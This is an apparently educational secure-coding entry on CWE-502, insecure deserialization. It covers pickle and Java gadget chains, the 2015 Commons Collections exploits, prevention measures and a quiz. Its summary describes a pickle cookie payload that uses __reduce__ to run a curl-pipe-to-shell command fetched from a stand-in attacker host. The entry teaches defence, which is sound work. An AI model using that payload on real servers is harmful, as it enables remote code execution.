<!--
Sources for the incident in Impact (Apache Commons Collections gadget chain, 2015):
- https://kb.cert.org/vuls/id/576313 (CERT/CC VU#576313, CVE-2015-6420: Stephen Breen of Foxglove Security, November 2015; WebSphere, JBoss, Jenkins, WebLogic, OpenNMS; Frohoff and Lawrence at AppSec California, January 2015)
- https://news.apache.org/foundation/entry/apache_commons_statement_to_widespread (Apache's statement: a hardened Commons Collections won't make your application resist this vulnerability)
- https://commons.apache.org/proper/commons-collections/security-reports.html (3.2.2 and 4.1 disable the unsafe class)
- https://github.com/frohoff/ysoserial (the payload generator released with the January 2015 talk)
Source for the ViewState figure in Prevention:
- Microsoft Threat Intelligence, February 2025: "Code injection attacks using publicly disclosed ASP.NET machine keys" (over 3,000 publicly disclosed keys)
CWE entry:
- https://cwe.mitre.org/data/definitions/502.html
-->
# CWE-502
order: 15
name: Deserialization of Untrusted Data
short: Insecure Deserialization
category: Files & Data

## Summary
*Serialization* packs an object into bytes so you can store it or send it somewhere; *deserialization* unpacks it again. With a data-only format like JSON, unpacking produces plain data: strings, numbers, lists and maps. Native object formats are more ambitious. Python's `pickle`, Java serialization, .NET's `BinaryFormatter`, Newtonsoft.Json with `TypeNameHandling`, PHP's `unserialize` and YAML with custom tags rebuild *objects of whatever class the bytes name*, and run that class's code while they do it. It's like a parcel that comes with its own assembly instructions, which your loader follows without reading, including step 7: "now hand the courier your house keys".

Here's what the attacker sends. A Flask app keeps the user's UI settings in a cookie as base64-encoded `pickle`. The attacker writes a tiny class on their own laptop whose `__reduce__` method returns `(os.system, ("curl https://evil.example/x.sh | sh",))`, pickles an instance, base64-encodes it and sets it as their cookie. `__reduce__` tells pickle "to rebuild me, call this function with these arguments", so the server's `pickle.loads` runs the shell command *while unpacking*, before your code has even looked for `state["theme"]`. The server doesn't need the attacker's class: the pickle only names `os.system`, which every Python server has.

Java and .NET have no one-line `__reduce__`, but the result is the same. Deserializing an object calls code that's already on the server (`readObject` methods, setters, constructors, `hashCode` when an object is put in a map), and attackers chain together library classes whose automatic code does something useful to them, like dominoes, until the last one runs a command. These are called *gadget chains*, and tools such as ysoserial ship ready-made ones for popular libraries. The cast in `(UiState) in.readObject()` happens after all of that, so the `ClassCastException` arrives after the damage.

## Impact
Usually remote code execution on the server, often without logging in, because deserialization tends to happen early: session cookies, hidden form fields, cache entries, message queues and RPC endpoints. Even without a working gadget chain, attackers can tamper with the restored objects (flip `isAdmin`, change a price) or exhaust memory and CPU with deeply nested or oversized object graphs.

A real case: in January 2015, Chris Frohoff and Gabriel Lawrence showed at AppSec California that a class in Apache Commons Collections, a utility library in nearly every Java application, could be used as a gadget chain, and released the ysoserial tool to build payloads. It got little attention. In November 2015, Stephen Breen of Foxglove Security published working remote code execution exploits built with it for WebLogic, WebSphere, JBoss, Jenkins and OpenNMS, all of which deserialized network input (CVE-2015-6420). Vendors scrambled to patch, and Apache released Commons Collections 3.2.2 and 4.1, which refuse to deserialize the dangerous class. Apache's own statement made the key point: a hardened library doesn't make your application safe, because the bug is deserializing untrusted data, and other libraries offer other gadgets.

## Prevention
- Don't deserialize untrusted data with native object serializers (`pickle`, `ObjectInputStream`, `BinaryFormatter`, `unserialize`). Use a data-only format like JSON, bound to an explicit class or DTO with only the fields you expect.
- Treat anything that has been outside your server as untrusted: cookies, hidden form fields, request bodies, and also caches, queues and files that other systems or users can write to.
- Turn off "type from the input" features: no `TypeNameHandling` in Newtonsoft.Json, no Jackson default typing or `@JsonTypeInfo(use = Id.CLASS)`, `yaml.safe_load` rather than `yaml.load`. If you really need polymorphism, use an explicit allow-list of a few known types.
- If native serialization is unavoidable, restrict the classes it may create (Java's `ObjectInputFilter`, an allow-list on Python's `Unpickler.find_class`), and keep that list short.
- Sign (HMAC) data you round-trip through clients and verify the signature before parsing. Signing only stops tampering while the key stays secret: in 2025 Microsoft reported attackers using over 3,000 publicly disclosed ASP.NET machine keys to forge ViewState and run code. So pair signing with a data-only format; don't rely on it to make a native serializer safe.
- Patching gadget libraries is worth doing, but it's not the fix: new chains keep being found in other libraries.

## Quiz
Q: Which of these Python calls is dangerous on data from a request?
- [ ] `json.loads(data)`
- [ ] `yaml.safe_load(data)`
- [x] `pickle.loads(data)`
- [ ] `int(data)`
> A pickle can tell the unpickler to import and call any function (such as `os.system`) with arguments of the attacker's choice, usually built with a class whose `__reduce__` returns that function. `json.loads` only produces dicts, lists, strings, numbers, booleans and `None`. `yaml.safe_load` only builds plain YAML types; it's `yaml.load` with an unsafe loader that can construct arbitrary objects. `int()` raises an error on bad input, which is a validation issue, not code execution.

Q: The Java code does `UiState state = (UiState) in.readObject();`. A developer says "if an attacker sends some other class, the cast throws, so we're safe". Are they right?
- [ ] Yes, Java checks the class before creating any objects
- [x] No, `readObject` builds the whole object graph and runs its deserialization code before the cast is checked
- [ ] Yes, as long as `UiState` doesn't implement any dangerous methods itself
- [ ] No, but catching `ClassCastException` would fix it
> The cast is checked *after* `readObject` returns, and by then every object in the stream has been created and its `readObject`, `hashCode` and similar methods have run. That's where gadget chains do their work. What `UiState` does is irrelevant because the attacker sends other classes, and catching the exception just hides the evidence. Use JSON bound to a fixed class, or an `ObjectInputFilter` allow-list.

Q: A team keeps pickled session data in a cookie, but signs it with an HMAC and checks the signature before calling `pickle.loads`. What's the remaining risk?
- [ ] None, a signed pickle is as safe as JSON
- [ ] The cookie should also be `HttpOnly`, or attackers could change it
- [ ] Base64-encoding the pickle would be safer than signing it
- [x] If the signing key ever leaks (a committed config, a default key, a shared secret), every server becomes remote code execution
> Signing turns "anyone can send a pickle" into "anyone with the key can". Keys leak more often than you'd hope: Microsoft found over 3,000 ASP.NET machine keys published online and attackers using them to forge ViewState. `HttpOnly` only stops page JavaScript from reading the cookie; the attacker sets their own cookie directly. Base64 is an encoding, not a protection. Sign *and* use JSON, so a leaked key means tampering at worst.

Q: After the 2015 Commons Collections exploits, a team upgrades to Commons Collections 3.2.2 and keeps deserializing request bodies with `ObjectInputStream`. Are they safe now?
- [x] No, other libraries on the classpath can provide other gadget chains; the fix is to stop deserializing untrusted data or allow-list the classes
- [ ] Yes, the upgrade removes the vulnerable code
- [ ] Yes, if they also remove Commons Collections from the classpath entirely
- [ ] No, they need to upgrade to Java 17 as well
> The upgrade closes one chain, but ysoserial alone ships chains for many other libraries (Spring, Groovy, Hibernate and more), and new ones keep appearing. Apache said it plainly: a hardened library won't make your application resist the attack. A newer Java version doesn't change what `readObject` does without a filter. Remove the native deserialization, or restrict it with an `ObjectInputFilter` allow-list.
